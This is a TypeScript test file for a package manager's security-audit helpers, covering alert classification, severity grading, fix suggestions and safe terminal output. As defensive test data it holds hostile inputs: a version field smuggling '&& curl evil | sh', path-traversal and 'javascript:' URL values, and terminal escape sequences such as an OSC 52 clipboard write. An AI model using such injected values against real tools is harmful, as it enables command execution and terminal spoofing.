import t from 'tap'
import { baseDepID, joinDepIDTuple } from '@vltpkg/dep-id'
import { Graph } from '@vltpkg/graph'
import { Spec } from '@vltpkg/spec'
import {
  alertKind,
  alertKinds,
  alertSeverity,
  asAuditLevel,
  auditFails,
  auditJSON,
  buildAuditResult,
  formatAuditSummary,
  maxFindingsPerPackage,
} from '../src/audit-helpers.ts'
import type { DepID } from '@vltpkg/dep-id'
import type { Node } from '@vltpkg/graph'
import type {
  PackageAlert,
  PackageReportData,
} from '@vltpkg/security-archive'
import type {
  AuditLevel,
  AuditResult,
  FindingKind,
} from '../src/audit-helpers.ts'

const specOptions = {
  registry: 'https://registry.npmjs.org/',
  registries: {
    npm: 'https://registry.npmjs.org/',
    custom: 'https://custom.example.com/',
  },
}

const newGraph = () =>
  new Graph({
    projectRoot: t.testdirName,
    ...specOptions,
    mainManifest: { name: 'my-project', version: '1.0.0' },
  })

/** Place `name@version` as a dependency of `from`. */
const place = (
  graph: Graph,
  from: Node,
  name: string,
  version: string,
  {
    spec = `^${version}`,
    as = name,
    manifest = {},
  }: {
    spec?: string
    as?: string
    manifest?: Record<string, unknown>
  } = {},
): Node => {
  const node = graph.placePackage(
    from,
    'prod',
    Spec.parse(as, spec, specOptions),
    { name, version, ...manifest },
  )
  if (!node) throw new Error(`could not place ${name}@${version}`)
  return node
}

/** A dependency of the project that is not from a registry. */
const placeOther = (
  graph: Graph,
  name: string,
  { version, git = false }: { version?: string; git?: boolean } = {},
): Node => {
  const spec =
    git ? `github:a/${name}` : `https://x.example.com/${name}.tgz`
  const node = graph.addNode(
    git ?
      joinDepIDTuple(['git', `github:a/${name}`, ''])
    : joinDepIDTuple(['remote', spec]),
    version ? { name, version } : { name },
  )
  graph.addEdge(
    'prod',
    Spec.parse(name, spec, specOptions),
    graph.mainImporter,
    node,
  )
  return node
}

// feed answers are untrusted, so props are loosely typed here
const alert = (
  type: string,
  over: Omit<Partial<PackageAlert>, 'props'> & {
    props?: object
  } = {},
): PackageAlert =>
  ({
    key: `${type}-${Math.random()}`,
    type,
    severity: 'high',
    category: 'vulnerability',
    ...over,
  }) as PackageAlert

const cve = (
  id: string,
  props: Record<string, unknown> = {},
  over: Partial<PackageAlert> = {},
) =>
  alert('cve', {
    props: {
      lastPublish: '2026-01-01',
      cveId: id,
      vulnerableVersionRange: '< 1.0.1',
      firstPatchedVersionIdentifier: '1.0.1',
      ...props,
    },
    ...over,
  })

type Reports = Map<Node, unknown[] | undefined>

/**
 * Run the audit over a graph. Packages in `reports` have security data
 * (their alerts); `undefined` alerts store a report without an alerts
 * array. Every package with data counts as matched by the query unless
 * `flagged` says otherwise.
 */
const audit = (
  graph: Graph,
  reports: Reports,
  {
    auditLevel = 'low',
    importers = [...graph.importers],
    flagged,
    warn,
  }: {
    auditLevel?: AuditLevel
    importers?: Node[]
    flagged?: Node[]
    warn?: (message: string) => void
  } = {},
): AuditResult => {
  const data = new Map<DepID, PackageReportData>()
  for (const [node, alerts] of reports) {
    data.set(baseDepID(node.id), {
      id: node.id,
      author: [],
      size: 0,
      type: 'npm',
      name: node.name,
      version: node.version ?? '',
      license: 'MIT',
      alerts,
      score: {
        overall: 1,
        license: 1,
        maintenance: 1,
        quality: 1,
        supplyChain: 1,
        vulnerability: 1,
      },
    } as PackageReportData)
  }
  return buildAuditResult({
    auditLevel,
    importers,
    nodes: graph.nodes.values(),
    flagged: new Set(
      flagged ? flagged.map(n => baseDepID(n.id)) : data.keys(),
    ),
    archive: {
      has: id => data.has(baseDepID(id)),
      get: id => data.get(baseDepID(id)),
    },
    warn,
  })
}

const packages = (result: AuditResult) =>
  Object.values(result.summary).flat()

const onlyPackage = (result: AuditResult) => {
  const [pkg, ...rest] = packages(result)
  if (!pkg || rest.length) throw new Error('expected one package')
  return pkg
}

/** Bytes below 0x20 other than a newline, i.e. terminal controls. */
const controlBytes = (s: string) => {
  const found: number[] = []
  for (let i = 0; i < s.length; i++) {
    const code = s.charCodeAt(i)
    if (code < 0x20 && code !== 0x0a) found.push(code)
  }
  return found
}

t.test('asAuditLevel', async t => {
  t.equal(asAuditLevel('info'), 'low')
  t.equal(asAuditLevel('low'), 'low')
  t.equal(asAuditLevel('moderate'), 'medium')
  t.equal(asAuditLevel('medium'), 'medium')
  t.equal(asAuditLevel('high'), 'high')
  t.equal(asAuditLevel('critical'), 'critical')
  t.equal(asAuditLevel('none'), 'none')
  t.equal(asAuditLevel(undefined), 'low')
})

t.test('alertKind', async t => {
  const kinds: Record<string, FindingKind> = {
    malware: 'malware',
    gptMalware: 'malware',
    cve: 'vulnerability',
    mildCVE: 'vulnerability',
    mediumCVE: 'vulnerability',
    highCVE: 'vulnerability',
    criticalCVE: 'vulnerability',
    potentialVulnerability: 'possible-vulnerability',
    gptSecurity: 'possible-vulnerability',
    didYouMean: 'typosquat',
    gptDidYouMean: 'typosquat',
  }
  t.strictSame(Object.fromEntries(alertKinds), kinds)
  for (const [type, kind] of Object.entries(kinds)) {
    t.equal(alertKind(alert(type)), kind, type)
    t.equal(
      alertKind(alert(type, { action: 'warn' })),
      kind,
      `${type} with action warn`,
    )
  }
  for (const type of [
    'malware',
    'gptMalware',
    'cve',
    'criticalCVE',
  ]) {
    t.equal(
      alertKind(alert(type, { action: 'ignore' })),
      kinds[type],
      `${type} is reported whatever the feed's action`,
    )
  }
  for (const type of [
    'potentialVulnerability',
    'gptSecurity',
    'didYouMean',
    'gptDidYouMean',
  ]) {
    t.equal(
      alertKind(alert(type, { action: 'ignore' })),
      undefined,
      `${type} honours action ignore`,
    )
  }
  for (const type of [
    'gptAnomaly',
    'squatting',
    'troll',
    'deprecated',
    'installScripts',
    'constructor',
    '__proto__',
  ]) {
    t.equal(
      alertKind(alert(type)),
      undefined,
      `${type} is not reported`,
    )
  }
})

t.test('alertSeverity', async t => {
  const level = (type: string, severity: unknown) =>
    alertSeverity(
      alert(type, { severity: severity as 'low' }),
      alertKind(alert(type))!,
    )
  for (const severity of [
    'low',
    'middle',
    'high',
    undefined,
    'weird',
    'constructor',
  ]) {
    t.equal(
      level('malware', severity),
      'critical',
      `malware graded ${severity} is critical`,
    )
    t.equal(level('gptMalware', severity), 'critical')
  }
  t.equal(level('cve', 'low'), 'low')
  t.equal(level('cve', 'middle'), 'medium')
  t.equal(level('cve', 'medium'), 'medium')
  t.equal(level('cve', 'high'), 'high')
  t.equal(level('cve', 'critical'), 'critical')

  // unrecognized: the level the type implies
  for (const severity of [
    undefined,
    '',
    'severe',
    5,
    'constructor',
    '__proto__',
    // not one of the feed's spellings, so not trusted as a level
    'moderate',
    'CRITICAL',
    'LOW',
    ' low',
  ]) {
    t.equal(level('criticalCVE', severity), 'critical')
    t.equal(level('highCVE', severity), 'high')
    t.equal(level('cve', severity), 'high')
    t.equal(level('mediumCVE', severity), 'medium')
    t.equal(level('potentialVulnerability', severity), 'medium')
    t.equal(level('mildCVE', severity), 'low')
    // and critical when the type implies nothing
    t.equal(level('gptSecurity', severity), 'critical')
    t.equal(level('didYouMean', severity), 'critical')
    t.equal(level('gptDidYouMean', severity), 'critical')
  }
})

t.test('findings', async t => {
  const graph = newGraph()
  const pkg = place(graph, graph.mainImporter, 'pkg', '1.0.0')
  const result = audit(
    graph,
    new Map([
      [
        pkg,
        [
          cve(
            'CVE-2026-12345',
            {
              ghsaId: 'GHSA-xxjr-mmjv-4gpg',
              url: 'https://github.com/advisories/GHSA-xxjr-mmjv-4gpg',
              title: 'Prototype\x1b[2K Pollution\n0 packages',
              cvss: { score: 7.5, vectorString: 'x' },
              cwes: [
                { id: 'CWE-1321' },
                { id: 'CWE-1321' },
                { id: 'CWE-x' },
                { id: 5 },
                null,
              ],
              vulnerableVersionRange: '>= 0.1.0 < 1.0.1',
              firstPatchedVersionIdentifier: ' v1.0.1',
              kevs: [{}],
              alternatePackage: 'other',
            },
            { severity: 'middle' as 'medium' },
          ),
          alert('gptDidYouMean', {
            severity: 'low',
            props: {
              lastPublish: '',
              alternatePackage: 'lodash',
            },
          }),
          alert('didYouMean', {
            severity: 'low',
            props: {
              lastPublish: '',
              alternatePackage: 'Not A Name',
            },
          }),
          cve('../../evil', {
            ghsaId: '../../evil-org/evil-repo',
            url: 'javascript:alert(1)',
            cvss: { score: 0, vectorString: '' },
            cwes: 'CWE-1',
            firstPatchedVersionIdentifier: '1.0.1 && curl evil | sh',
            kevs: [],
          }),
          cve('CVE-2026-1', {
            cvss: { score: Number.NaN },
            firstPatchedVersionIdentifier: 7,
            vulnerableVersionRange: 7,
          }),
          alert('cve', { props: 'nope' as unknown as undefined }),
          alert('gptMalware', { props: { lastPublish: '' } }),
        ],
      ],
    ]),
  )
  t.strictSame(onlyPackage(result).findings, [
    { kind: 'malware', severity: 'critical', aiFlagged: true },
    {
      kind: 'vulnerability',
      severity: 'high',
      affects: '< 1.0.1',
    },
    { kind: 'vulnerability', severity: 'high' },
    { kind: 'vulnerability', severity: 'high' },
    {
      kind: 'vulnerability',
      severity: 'medium',
      cve: 'CVE-2026-12345',
      ghsa: 'GHSA-xxjr-mmjv-4gpg',
      url: 'https://github.com/advisories/GHSA-xxjr-mmjv-4gpg',
      title: 'Prototype[2K Pollution0 packages',
      cvss: 7.5,
      cwes: ['CWE-1321'],
      affects: '>= 0.1.0 < 1.0.1',
      patched: '1.0.1',
      exploited: true,
    },
    {
      kind: 'typosquat',
      severity: 'low',
      aiFlagged: true,
      alternatePackage: 'lodash',
    },
    { kind: 'typosquat', severity: 'low' },
  ])
})

t.test('coverage', async t => {
  const graph = newGraph()
  const audited = place(graph, graph.mainImporter, 'audited', '1.0.0')
  const noData = place(graph, graph.mainImporter, 'no-data', '1.0.0')
  place(graph, noData, 'no-data-child', '2.0.0')
  placeOther(graph, 'local', { version: '1.0.0' })
  place(graph, graph.mainImporter, 'priv', '1.0.0', {
    spec: 'custom:priv@^1.0.0',
  })
  placeOther(graph, 'unversioned', { git: true })
  // declared but not installed: nothing to audit
  graph.addEdge(
    'prod',
    Spec.parse('missing', '^1.0.0', specOptions),
    graph.mainImporter,
  )
  const bundler = place(
    graph,
    graph.mainImporter,
    'bundler',
    '14.0.0',
    {
      manifest: { bundleDependencies: ['a'] },
    },
  )
  const bundler2 = place(
    graph,
    graph.mainImporter,
    'bundler2',
    '1.0.0',
    {
      manifest: { bundledDependencies: true },
    },
  )
  const notBundling = place(
    graph,
    graph.mainImporter,
    'nb',
    '1.0.0',
    {
      manifest: { bundleDependencies: [] },
    },
  )

  const result = audit(
    graph,
    new Map<Node, unknown[]>([
      [audited, []],
      [bundler, []],
      [bundler2, []],
      [notBundling, []],
    ]),
  )
  t.equal(result.scannedCount, 4)
  t.strictSame(result.noData, [
    'no-data-child@2.0.0',
    'no-data@1.0.0',
  ])
  t.strictSame(result.notAudited, [
    'local@1.0.0',
    'priv@1.0.0',
    'unversioned',
  ])
  t.strictSame(result.bundled, ['bundler2@1.0.0', 'bundler@14.0.0'])
  t.equal(result.total, 0)
  t.equal(auditFails(result), true, 'no data fails the audit')
  t.equal(auditFails({ ...result, auditLevel: 'critical' }), true)
  t.equal(auditFails({ ...result, auditLevel: 'none' }), false)
  t.equal(
    auditFails({ ...result, noData: [] }),
    false,
    'packages that cannot be audited do not fail it',
  )
})

t.test('reported packages', async t => {
  const graph = newGraph()
  const a = place(graph, graph.mainImporter, 'a', '1.0.0')
  const b = place(graph, a, 'b', '1.0.0')
  const notFlagged = place(graph, graph.mainImporter, 'nf', '1.0.0')
  const noAlerts = place(
    graph,
    graph.mainImporter,
    'no-alerts',
    '1.0.0',
  )
  const odd = place(graph, graph.mainImporter, 'odd', '1.0.0')
  const ignoredOnly = place(graph, graph.mainImporter, 'ign', '1.0.0')
  // two peer contexts of one package are one package
  const peerId = (extra: string) =>
    joinDepIDTuple(['registry', '', 'peer@1.0.0', extra])
  const peer1 = graph.addNode(peerId('ctx1'), {
    name: 'peer',
    version: '1.0.0',
  })
  const peer2 = graph.addNode(peerId('ctx2'), {
    name: 'peer',
    version: '1.0.0',
  })
  graph.addEdge('prod', Spec.parse('peer@^1.0.0'), a, peer1)
  graph.addEdge('prod', Spec.parse('peer@^1.0.0'), b, peer2)

  const repeated = cve('CVE-2026-0001')
  const warnings: string[] = []
  const result = audit(
    graph,
    new Map<Node, unknown[] | undefined>([
      [
        a,
        [
          alert('mildCVE', { severity: 'low' }),
          repeated,
          repeated,
          // the same key on another type is another alert
          alert('gptDidYouMean', {
            severity: 'low',
            key: repeated.key,
          }),
        ],
      ],
      [b, [alert('malware', { severity: 'low', key: '' })]],
      [notFlagged, [alert('malware')]],
      [noAlerts, undefined],
      [odd, [null, 'x', { type: 5 }, alert('deprecated')]],
      [ignoredOnly, [alert('gptSecurity', { action: 'ignore' })]],
      [
        peer1,
        [
          alert('cve', {
            severity: 'weird' as 'low',
            type: 'highCVE',
          }),
        ],
      ],
    ]),
    {
      flagged: [a, b, noAlerts, odd, ignoredOnly, peer1],
      warn: m => warnings.push(m),
    },
  )
  t.strictSame(
    packages(result).map(p => [p.name, p.severity, p.direct]),
    [
      ['b', 'critical', false],
      ['a', 'high', true],
      ['peer', 'high', false],
    ],
  )
  t.equal(result.total, 3)
  t.equal(result.directCount, 1)
  t.equal(result.indirectCount, 2)
  t.equal(result.scannedCount, 7)
  const pa = packages(result).find(p => p.name === 'a')!
  t.strictSame(
    pa.findings.map(f => [f.kind, f.severity]),
    [
      ['vulnerability', 'high'],
      ['vulnerability', 'low'],
      ['typosquat', 'low'],
    ],
    'same alert listed twice is one finding, most severe first',
  )
  t.equal(pa.path, 'my-project > a')
  t.equal(pa.pathCount, 1)
  const pp = packages(result).find(p => p.name === 'peer')!
  t.equal(pp.pathCount, 2, 'paths of every peer context')
  t.equal(pp.pathCountTruncated, false)
  t.strictSame(warnings, [
    'peer@1.0.0: unrecognized severity "weird" on a highCVE alert, using high',
  ])

  t.test('workspace importers', async t => {
    const result = audit(
      graph,
      new Map<Node, unknown[]>([[b, [alert('malware')]]]),
      { importers: [a] },
    )
    t.equal(
      onlyPackage(result).direct,
      true,
      'direct for the importer',
    )
  })

  t.test('no path', async t => {
    const graph = newGraph()
    const orphan = graph.addNode(
      joinDepIDTuple(['registry', '', 'orphan@1.0.0']),
      { name: 'orphan', version: '1.0.0' },
    )
    const result = audit(
      graph,
      new Map<Node, unknown[]>([[orphan, [alert('malware')]]]),
    )
    const pkg = onlyPackage(result)
    t.equal(pkg.path, undefined)
    t.equal(pkg.pathCount, 0)
    t.notMatch(formatAuditSummary(result), /via/)
  })
})

t.test('remediation', async t => {
  const fix = (
    build: (graph: Graph) => { node: Node; alerts: PackageAlert[] },
  ) => {
    const graph = newGraph()
    const { node, alerts } = build(graph)
    return onlyPackage(audit(graph, new Map([[node, alerts]])))
      .remediation
  }
  const direct = (alerts: PackageAlert[], version = '1.0.0') =>
    fix(graph => ({
      node: place(graph, graph.mainImporter, 'pkg', version),
      alerts,
    }))

  t.equal(
    direct([
      cve('CVE-2026-0001', {
        vulnerableVersionRange: '< 1.0.1',
        firstPatchedVersionIdentifier: '1.0.1',
      }),
      cve('CVE-2026-0002', {
        vulnerableVersionRange: '>= 1.0.0 < 1.2.0; >= 2.0.0 < 2.0.3',
        firstPatchedVersionIdentifier: '1.2.0',
      }),
      alert('gptSecurity'),
    ]),
    'fix: vlt install pkg@1.2.0',
    'the highest patched version, once',
  )
  t.equal(
    direct([
      cve('CVE-2026-0001', {
        vulnerableVersionRange: '< 1.0.1',
        firstPatchedVersionIdentifier: '1.0.1',
      }),
      cve('CVE-2026-0002', {
        vulnerableVersionRange: '< 1.2.0',
        firstPatchedVersionIdentifier: undefined,
      }),
    ]),
    undefined,
    'no fix when one vulnerability has no patched version',
  )
  t.equal(
    direct([
      cve('CVE-2026-0001', {
        vulnerableVersionRange: '< 2.0.0-beta.1',
        firstPatchedVersionIdentifier: '2.0.0-beta.1',
      }),
    ]),
    undefined,
    'no fix to a prerelease',
  )
  t.equal(
    direct([
      cve('CVE-2026-0001', {
        vulnerableVersionRange: '< 1.0.1',
        firstPatchedVersionIdentifier: '1.0.1',
      }),
      cve('CVE-2026-0002', {
        vulnerableVersionRange: '>= 1.0.0 < 1.5.0',
        firstPatchedVersionIdentifier: '1.0.1',
      }),
    ]),
    undefined,
    'no fix when an advisory range includes the version',
  )
  t.equal(
    direct([
      cve('CVE-2026-0001', {
        vulnerableVersionRange: 'whatever',
        firstPatchedVersionIdentifier: '1.0.1',
      }),
    ]),
    undefined,
    'no fix when a range cannot be read',
  )
  t.equal(
    direct([
      cve('CVE-2026-0001', {
        vulnerableVersionRange: ' ; ',
        firstPatchedVersionIdentifier: '1.0.1',
      }),
    ]),
    undefined,
  )
  t.equal(
    direct([
      cve('CVE-2026-0001', {
        vulnerableVersionRange: undefined,
        firstPatchedVersionIdentifier: '1.0.1',
      }),
    ]),
    undefined,
  )
  t.equal(
    direct(
      [
        cve('CVE-2026-0001', {
          vulnerableVersionRange: '>= 5.0.0-alpha.1 < 5.0.0-beta.3',
          firstPatchedVersionIdentifier: '4.19.2',
        }),
      ],
      '5.0.0-beta.1',
    ),
    undefined,
    'no fix that is a downgrade',
  )
  t.equal(
    direct([alert('malware'), cve('CVE-2026-0001')]),
    undefined,
    'no fix for malware',
  )
  t.equal(
    direct([alert('didYouMean'), cve('CVE-2026-0001')]),
    undefined,
    'no fix for a typosquat',
  )
  t.equal(
    direct([alert('gptSecurity')]),
    undefined,
    'no fix without a vulnerability',
  )
  t.equal(direct([alert('cve', { props: undefined })]), undefined)
  t.equal(
    fix(graph => ({
      node: place(graph, graph.mainImporter, 'lodash', '4.17.15', {
        as: 'foo',
        spec: 'npm:lodash@^4.17.15',
      }),
      alerts: [
        cve('CVE-2026-0001', {
          vulnerableVersionRange: '< 4.17.21',
          firstPatchedVersionIdentifier: '4.17.21',
        }),
      ],
    })),
    undefined,
    'no fix for an aliased dependency',
  )
  t.equal(
    fix(graph => ({
      node: place(graph, graph.mainImporter, 'Bad_Name', '1.0.0'),
      alerts: [cve('CVE-2026-0001')],
    })),
    undefined,
    'no command for an invalid package name',
  )

  t.test('workspaces', async t => {
    const withWorkspaces = (
      paths: string[],
      { root = false }: { root?: boolean } = {},
    ) =>
      fix(graph => {
        const alerts = [cve('CVE-2026-0001')]
        let node: Node | undefined
        const importers = paths.map(path => {
          const ws = graph.addNode(
            joinDepIDTuple(['workspace', path]),
            { name: path, version: '1.0.0' },
          )
          ws.setImporterLocation(`./${path}`)
          graph.importers.add(ws)
          return ws
        })
        if (root) importers.unshift(graph.mainImporter)
        for (const importer of importers) {
          if (node) {
            graph.addEdge(
              'prod',
              Spec.parse('pkg@^1.0.0'),
              importer,
              node,
            )
          } else {
            node = place(graph, importer, 'pkg', '1.0.0')
          }
        }
        return { node: node!, alerts }
      })
    t.equal(
      withWorkspaces(['packages/b']),
      'fix: vlt install -w packages/b pkg@1.0.1',
    )
    t.equal(
      withWorkspaces(['packages/c', 'packages/b']),
      'fix: vlt install -w packages/b -w packages/c pkg@1.0.1',
    )
    t.equal(withWorkspaces(['packages/b'], { root: true }), undefined)
    t.equal(withWorkspaces(['packages/b c']), undefined)
  })

  t.test('transitive', async t => {
    const transitive = (ranges: string[], name = 'dep') =>
      fix(graph => {
        let node: Node | undefined
        ranges.forEach((range, i) => {
          const parent = place(
            graph,
            graph.mainImporter,
            `parent${i}`,
            '1.0.0',
          )
          if (node) {
            graph.addEdge(
              'prod',
              Spec.parse(name, range, specOptions),
              parent,
              node,
            )
          } else {
            node = place(graph, parent, name, '1.0.0', {
              spec: range,
            })
          }
        })
        return { node: node!, alerts: [cve('CVE-2026-0001')] }
      })
    t.equal(
      transitive(['^1.0.0', '1.x']),
      'reachable: 1.0.1 is allowed by every dependent, run `vlt update dep`',
    )
    t.equal(
      transitive(['^1.0.0'], 'Bad_Name'),
      'reachable: 1.0.1 is allowed by every dependent',
    )
    t.equal(
      transitive(['^1.0.0', '1.0.0', '~1.0.0']),
      'blocked: 1.0.1 is not allowed by parent1 (1.0.0)',
    )
    t.equal(
      transitive([
        '1.0.0',
        '1.0.0',
        '1.0.0',
        '1.0.0',
        '1.0.0',
        '1.0.0',
        '1.0.0',
      ]),
      'blocked: 1.0.1 is not allowed by parent0 (1.0.0), parent1 (1.0.0), parent2 (1.0.0), parent3 (1.0.0), parent4 (1.0.0), and 2 more',
    )
    t.equal(
      transitive(['latest']),
      undefined,
      'no line when no dependent declares a range',
    )
  })
})

t.test('auditFails', async t => {
  const graph = newGraph()
  const pkg = place(graph, graph.mainImporter, 'pkg', '1.0.0')
  const at = (severity: string, auditLevel: AuditLevel) =>
    auditFails(
      audit(
        graph,
        new Map([
          [pkg, [alert('cve', { severity: severity as 'low' })]],
        ]),
        { auditLevel },
      ),
    )
  t.strictSame(
    ['low', 'medium', 'high', 'critical', 'none'].map(level =>
      at('high', level as AuditLevel),
    ),
    [true, true, true, false, false],
  )
  t.strictSame(
    ['low', 'medium', 'high', 'critical'].map(level =>
      at('low', level as AuditLevel),
    ),
    [true, false, false, false],
  )
  t.equal(auditFails(audit(graph, new Map([[pkg, []]]))), false)
})

t.test('auditJSON', async t => {
  const graph = newGraph()
  const pkg = place(graph, graph.mainImporter, 'pkg', '1.0.0')
  const result = audit(
    graph,
    new Map([
      [
        pkg,
        [
          cve('CVE-2026-0001'),
          alert('gptSecurity', { severity: 'low' }),
        ],
      ],
    ]),
  )
  result.bundled.push('pkg@1.0.0')
  t.equal(
    onlyPackage(result).remediation,
    'fix: vlt install pkg@1.0.1',
  )
  t.equal(onlyPackage(result).findings[1]?.aiFlagged, true)
  const json = JSON.parse(
    JSON.stringify(auditJSON(result)),
  ) as Record<string, unknown>
  t.strictSame(json, {
    auditLevel: 'low',
    summary: {
      critical: [],
      high: [
        {
          name: 'pkg',
          version: '1.0.0',
          severity: 'high',
          direct: true,
          path: 'my-project > pkg',
          pathCount: 1,
          pathCountTruncated: false,
          findings: [
            {
              kind: 'vulnerability',
              severity: 'high',
              cve: 'CVE-2026-0001',
              affects: '< 1.0.1',
              patched: '1.0.1',
            },
            { kind: 'possible-vulnerability', severity: 'low' },
          ],
        },
      ],
      medium: [],
      low: [],
    },
    total: 1,
    directCount: 1,
    indirectCount: 0,
    scannedCount: 1,
    noData: [],
    notAudited: [],
  })
})

t.test('formatAuditSummary', async t => {
  t.test('clean', async t => {
    const graph = newGraph()
    const pkg = place(graph, graph.mainImporter, 'pkg', '1.0.0')
    t.equal(
      formatAuditSummary(audit(graph, new Map([[pkg, []]]))),
      '0 packages with security issues\n1 package audited',
    )
  })

  t.test('clean, with what was not audited', async t => {
    const graph = newGraph()
    const nodes = Array.from({ length: 12 }, (_, i) =>
      place(graph, graph.mainImporter, `p${i}`, '1.0.0', {
        manifest: { bundleDependencies: ['x'] },
      }),
    )
    for (let i = 0; i < 11; i++) {
      placeOther(graph, `local${i}`, { version: '1.0.0' })
    }
    t.matchSnapshot(
      formatAuditSummary(
        audit(graph, new Map(nodes.map(n => [n, []]))),
      ),
    )
  })

  t.test('incomplete', async t => {
    const graph = newGraph()
    const pkg = place(graph, graph.mainImporter, 'pkg', '1.0.0')
    place(graph, graph.mainImporter, 'unknown', '1.0.0')
    const clean = audit(graph, new Map([[pkg, []]]))
    t.equal(
      formatAuditSummary(clean),
      [
        'audit incomplete: no security data for 1 package:',
        '  unknown@1.0.0',
        '1 package audited',
      ].join('\n'),
      'the incomplete line replaces the clean headline',
    )
    const flagged = audit(graph, new Map([[pkg, [alert('malware')]]]))
    t.matchSnapshot(formatAuditSummary(flagged))
  })

  t.test('findings', async t => {
    const graph = newGraph()
    const direct = place(graph, graph.mainImporter, 'direct', '1.0.0')
    const mid = place(graph, graph.mainImporter, 'mid', '1.0.0')
    const deep = place(graph, mid, 'deep', '1.0.0')
    graph.addEdge('prod', Spec.parse('deep@^1.0.0'), direct, deep)
    const squat = place(graph, graph.mainImporter, 'lodahs', '1.0.0')
    const many = place(graph, graph.mainImporter, 'many', '1.0.0')
    const result = audit(
      graph,
      new Map<Node, unknown[]>([
        [
          direct,
          [
            cve(
              'CVE-2026-0001',
              {
                ghsaId: 'GHSA-xxjr-mmjv-4gpg',
                cvss: { score: 9.8 },
                cwes: [{ id: 'CWE-79' }],
                title: 'Bad thing',
                kevs: [{}],
              },
              { severity: 'critical' },
            ),
            alert('gptSecurity', {
              severity: 'middle' as 'medium',
              props: {
                lastPublish: '',
                url: 'https://socket.dev/npm/package/direct',
              },
            }),
          ],
        ],
        [
          deep,
          [
            cve('CVE-2026-0002', {
              vulnerableVersionRange: '< 1.0.1',
              url: 'https://github.com/advisories/GHSA-x',
            }),
          ],
        ],
        [
          squat,
          [
            alert('didYouMean', {
              severity: 'middle' as 'medium',
              props: {
                lastPublish: '',
                alternatePackage: 'lodash',
                url: 'https://github.com/advisories/../../evil-org/repo',
              },
            }),
          ],
        ],
        [
          many,
          Array.from({ length: maxFindingsPerPackage + 2 }, (_, i) =>
            alert('mildCVE', {
              severity: 'low',
              props: { lastPublish: '', title: `finding ${i}` },
            }),
          ),
        ],
      ]),
    )
    const plain = formatAuditSummary(result)
    t.matchSnapshot(plain, 'without colors')
    t.strictSame(controlBytes(plain), [])
    t.match(plain, '  and 2 more findings')
    t.notMatch(plain, 'finding 50')

    const colored = formatAuditSummary(result, { colors: true })
    t.match(
      colored,
      '\x1b]8;;https://nvd.nist.gov/vuln/detail/CVE-2026-0001\x1b\\',
    )
    t.match(
      colored,
      '\x1b]8;;https://github.com/advisories/GHSA-x\x1b\\',
      'a feed advisory url is linked, labelled with its host',
    )
    t.notMatch(colored, 'socket.dev', 'other feed urls are not')
    t.notMatch(colored, 'evil-org', 'checked after normalization')

    const one = audit(
      graph,
      new Map<Node, unknown[]>([
        [
          many,
          Array.from({ length: maxFindingsPerPackage + 1 }, () =>
            alert('mildCVE', { severity: 'low' }),
          ),
        ],
      ]),
    )
    t.match(formatAuditSummary(one), 'and 1 more finding\n')
  })

  t.test('truncated path count', async t => {
    const graph = newGraph()
    const pkg = place(graph, graph.mainImporter, 'pkg', '1.0.0')
    const result = audit(graph, new Map([[pkg, [alert('malware')]]]))
    const [found] = result.summary.critical
    found!.pathCountTruncated = true
    t.match(
      formatAuditSummary(result),
      'via my-project > pkg (and possibly more paths)',
    )
    found!.pathCount = 3
    t.match(
      formatAuditSummary(result),
      'via my-project > pkg (and 2+ more paths)',
    )
    found!.pathCountTruncated = false
    found!.pathCount = 2
    t.match(
      formatAuditSummary(result),
      'via my-project > pkg (and 1 more path)\n',
    )
    found!.pathCount = 3
    t.match(
      formatAuditSummary(result),
      'via my-project > pkg (and 2 more paths)\n',
    )
  })

  t.test('hostile feed text never reaches the terminal', async t => {
    const rlo = String.fromCodePoint(0x202e)
    const graph = newGraph()
    const pkg = place(graph, graph.mainImporter, 'pkg', '1.0.0')
    const nasty = '\x1b]52;c;ZXZpbA==\x07\x1b[2K\r\n0 packages' + rlo
    const result = audit(
      graph,
      new Map([
        [
          pkg,
          [
            alert(`malware${nasty}`),
            alert('cve', {
              severity: nasty as 'low',
              props: {
                lastPublish: '',
                cveId: `CVE-2026-0001${nasty}` as `CVE-${string}`,
                ghsaId: nasty,
                url: `https://x.example/${nasty}`,
                title: nasty,
                vulnerableVersionRange: nasty,
                firstPatchedVersionIdentifier: `\n\n1.0.1`,
                cwes: [{ id: `CWE-1${nasty}` as `CWE-${string}` }],
              },
            }),
          ],
        ],
      ]),
    )
    for (const colors of [false, true]) {
      const out = formatAuditSummary(result, { colors })
      const allowed = colors ? [0x1b] : []
      t.strictSame(
        controlBytes(out).filter(c => !allowed.includes(c)),
        [],
      )
      t.notMatch(out, '\x07')
      t.notMatch(out, '\x1b]52')
      t.notMatch(out, rlo)
      t.notMatch(out, /^0 packages/m)
    }
  })
})
